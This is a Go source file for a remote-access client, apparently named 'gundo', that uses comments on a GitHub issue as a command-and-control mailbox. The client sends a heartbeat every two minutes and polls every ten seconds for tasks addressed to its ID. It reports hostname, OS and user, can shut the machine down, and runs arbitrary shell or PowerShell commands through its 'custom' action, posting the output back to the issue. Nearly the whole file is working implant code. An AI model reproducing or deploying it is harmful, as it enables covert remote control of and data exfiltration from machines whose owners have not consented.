package main

import (
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"gundo/internal/github"
	"gundo/internal/protocol"
)

// fixed client version rep
const clientVersion = "0.1.0"

// in memory state that payload/process is running.
// It gives us a place to handle client specific behavior

type Client struct {
	ID        string
	Version   string
	StartedAt time.Time
	// set of task ID already handled to avoid duplicate execution
	// MB: Gonna keep this out for now given our program has no cases that could lead to dupe IDs. but of course in terms of the merit of engineering edge cases do happen and should be built into handle those
	// Processed map[string]struct{}
}

// function to create a new client struct in memory and returns its address.
// that way we can actually modify the values in memory rather than a copy
func newClient(clientID string) *Client {
	return &Client{
		ID:        clientID,
		Version:   clientVersion,
		StartedAt: time.Now().UTC(),
	}
}

// ── Command execution ──────────────────────────────────────────────────────────

// execute runs a shell command and returns its combined stdout+stderr.
// Uses the platform's native shell so pipes, redirects, env vars, etc. all work.
// og from ki

func execute(cmd string) string {
	trimmed := strings.TrimSpace(cmd)

	// Intercept 'cd' so directory changes persist across commands.
	if strings.EqualFold(trimmed, "cd") || strings.HasPrefix(strings.ToLower(trimmed), "cd ") {
		return handleCd(trimmed)
	}

	var c *exec.Cmd
	switch runtime.GOOS {
	case "windows":
		c = exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", cmd)
	default:
		c = exec.Command("/bin/sh", "-c", cmd)
	}

	out, err := c.CombinedOutput()
	result := strings.TrimSpace(string(out))

	if err != nil {
		if result != "" {
			return fmt.Sprintf("%s\n[exit error: %s]", result, err)
		}
		return fmt.Sprintf("[exit error: %s]", err)
	}
	if result == "" {
		return "[command produced no output]"
	}
	return result
}

// handleCd changes the process working directory so subsequent commands inherit it.
// Child shells can't change the parent's cwd, so we do it here.
func handleCd(cmd string) string {
	target := strings.TrimSpace(cmd[2:]) // strip 'cd'
	target = strings.Trim(target, `"'`)  // strip quotes

	if target == "" {
		cwd, err := os.Getwd()
		if err != nil {
			return fmt.Sprintf("[error getting cwd: %s]", err)
		}
		return cwd
	}

	if target == "~" || strings.HasPrefix(target, "~/") || strings.HasPrefix(target, `~\`) {
		home, err := os.UserHomeDir()
		if err == nil {
			if target == "~" {
				target = home
			} else {
				target = filepath.Join(home, target[2:])
			}
		}
	}

	if err := os.Chdir(target); err != nil {
		return fmt.Sprintf("cd: %s", err)
	}

	newDir, err := os.Getwd()
	if err != nil {
		return target
	}
	return newDir
}

/*

Client Behaviour:

1. protocol.GundoMessage Task recieved
2. client handles/executes task (client.handleTask(gundotask))
3. inspects the task action (ping, echo, stauts, etc.)
4. return the result as a protocol.GundoMessage onto repo
*/

func (c *Client) handleTask(task protocol.GundoMessage) protocol.GundoMessage {

	// Every result needs these common fields.
	// take task from param --> drop it in to start building result return struct --> populate struct with output and return it
	result := protocol.GundoMessage{
		Type:      "result",
		TaskID:    task.TaskID,
		ClientID:  c.ID,
		Status:    "success",
		Timestamp: time.Now().UTC().Format(time.RFC3339),
	}

	// Run only explicitly supported Gundo actions.
	switch task.Action {

	case "ping":
		result.Output = "pong"

	case "get_hostname":
		hostname, err := os.Hostname()
		if err != nil {
			result.Status = "error"
			result.Output = err.Error()
			break
		}

		result.Output = hostname

	case "get_os":
		result.Output = runtime.GOOS

	case "get_user":
		currentUser, err := user.Current()
		if err != nil {
			result.Status = "error"
			result.Output = err.Error()
			break
		}

		result.Output = currentUser.Username

	case "shutdown":
		result.Output = "shutdown scheduled"
		go func() {
			time.Sleep(1 * time.Second) // allow network response to flush
			if runtime.GOOS == "windows" {
				_ = exec.Command("shutdown", "/s", "/t", "0").Run()
			} else {
				_ = exec.Command("shutdown", "-h", "now").Run()
			}
		}()

	case "custom":
		if task.Command == "" {
			result.Status = "error"
			result.Output = "no command provided"
			break
		}
		result.Output = execute(task.Command)
	default:
		result.Status = "error"
		result.Output = "unsupported action"
	}

	return result
}

// heartbeat to check health of client

func (c *Client) createHeartbeat() protocol.GundoMessage {
	// new gundo mesaget ype of heartbeat
	return protocol.GundoMessage{
		Type:      "heartbeat",
		ClientID:  c.ID,
		Status:    "online",
		Timestamp: time.Now().UTC().Format(time.RFC3339),
	}
}

func (c *Client) heartbeatLoop(issueNumber int) {

	// Send one immediately when the client starts.
	heartbeat := c.createHeartbeat()

	if err := github.CreateComment(issueNumber, heartbeat); err != nil {
		fmt.Printf("Heartbeat failed: %v\n", err)
	} else {
		fmt.Println("[+] Heartbeat sent")
	}

	// ticker to track the time on the heartbeat

	ticker := time.NewTicker(2 * time.Minute)
	defer ticker.Stop()

	// happens based on range of the ticker to create a new heatbeat message
	for range ticker.C {
		heartbeat := c.createHeartbeat()

		// if the heartbeat comment cant be made then the system is gone
		if err := github.CreateComment(issueNumber, heartbeat); err != nil {
			fmt.Printf("Heartbeat failed: %v\n", err)
			continue
		}

		fmt.Println("[+] Heartbeat sent")
	}
}

func (c *Client) pollTasks(issueNumber int) {

	// Get the comments that already exist when the client starts.
	comments, err := github.ListComments(issueNumber)
	if err != nil {
		fmt.Printf("Error getting initial comments: %v\n", err)
		return
	}

	// Keep the existing startup behavior: bookmark history without executing it.
	var checkpoint github.CommentCheckpoint
	if _, err := checkpoint.Accept(comments); err != nil {
		fmt.Printf("Error establishing comment bookmark: %v\n", err)
		return
	}

	fmt.Printf("[+] Client %s listening for tasks...\n", c.ID)

	for {
		if err := c.pollTasksOnce(
			issueNumber,
			&checkpoint,
			github.ListCommentsSince,
			github.CreateComment,
		); err != nil {
			fmt.Printf("Error polling comments: %v\n", err)
		}
		time.Sleep(10 * time.Second)
	}
}

// One iteration is separate from the timer so mocked tests can exercise the
// actual task filtering and result posting without starting an endless loop.
// replaced the huge loop inside of pollTasks
func (c *Client) pollTasksOnce(issueNumber int, checkpoint *github.CommentCheckpoint,
	list func(int, time.Time) ([]github.IssueComment, error), post func(int, protocol.GundoMessage) error) error {
	comments, err := checkpoint.Poll(issueNumber, list)
	if err != nil {
		return err
	}
	// The bookmark includes all inspected comment types; only matching tasks run.
	for _, comment := range comments {

		// Convert the GitHub comment body into a Gundo message.
		message, err := protocol.ParseGundoMessage(comment.Body)
		if err != nil {
			fmt.Printf("Ignoring non-Gundo comment: %v\n", err)
			continue
		}

		// The client only executes task messages.
		if message.Type != "task" {
			continue
		}

		// Ignore tasks intended for a different client.
		if message.TargetClientID != c.ID {
			continue
		}

		fmt.Printf(
			"[+] Task received: %s (%s)\n",
			message.TaskID,
			message.Action,
		)

		// execute our supported action
		// supported action takes the struct, builds a new one, and returns it
		result := c.handleTask(message)

		// Send the result back through the same GitHub mailbox.
		err = post(issueNumber, result)
		if err != nil {
			fmt.Printf(
				"Error posting result for task %s: %v\n",
				message.TaskID,
				err,
			)
			continue
		}

		fmt.Printf(
			"[+] Result sent for task %s: %s\n",
			message.TaskID,
			result.Output,
		)
	}
	return nil
}
